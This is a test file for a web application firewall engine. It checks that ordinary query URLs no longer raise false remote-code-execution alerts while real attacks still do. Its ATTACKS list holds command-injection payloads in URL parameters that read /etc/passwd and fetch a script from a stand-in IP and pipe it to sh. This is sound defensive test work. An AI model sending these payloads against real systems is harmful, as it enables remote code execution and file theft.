import { describe, expect, it } from 'vitest';
import { CrsEngine } from '../engine.js';

// Each of these raised "Attack [RCE]" at critical on our own sites (2026-12-25).
const EVERYDAY = [
  '/rest/v1/gigs?select=id%2Ctitle&status=eq.active&skills_required=ov.%7Bpython%2Cfastapi%2Clinux%2Cself-hosting%7D&limit=15',
  '/rest/v1/gigs?skills_required=ov.%7BPython%2Cpython%2CPYTHON%7D',
  '/recent-changes/read?p=https%3A%2F%2Fexample.org%2Fworks%2FOL1W%3Fm%3Ddiff%26b%3D3',
  '/a/read?p=https%3A%2F%2Fexample.org%2F%3Fimage%3Dlab%253Awip%253Abosch.jpg%26ns%3Dlab%253Awip%26tab_details%3Dhistory%26media_do%3Ddiff%26do%3Dmedia',
  '/login?next=%2Fa-podcast%2Fread%3Fp%3DGCC25090%26lang%3Des',
  `/api/v1/votes?apps=ai-music-live-and-on-demand,capo-master,${Array.from({ length: 30 }, (_, i) => `some-app-${i}`).join(',')},stem-splitter-ai`,
];

const ATTACKS = [
  '/rest/v1/gigs?skills_required=ov.%7Bpython%7D%3Bcat+/etc/passwd',
  '/x?p=%7Bcat,/etc/passwd%7D',
  '/x?p=https://example.org/%3Bcurl+http://203.0.113.9/x%7Csh',
  '/x?p=https://example.org/%26curl+http://203.0.113.9/x',
  '/x?p=$(curl+http://203.0.113.9/x)',
];

describe('everyday requests on our own sites', () => {
  const engine = new CrsEngine();
  it.each(EVERYDAY)('is not an attack: %s', (uri) => {
    const a = engine.assess({ method: 'GET', uri });
    expect(a.matches.map((m) => m.id)).toEqual([]);
  });
  it.each(ATTACKS)('still is: %s', (uri) => {
    const a = engine.assess({ method: 'GET', uri });
    expect(a.score).toBeGreaterThanOrEqual(a.threshold);
  });
});
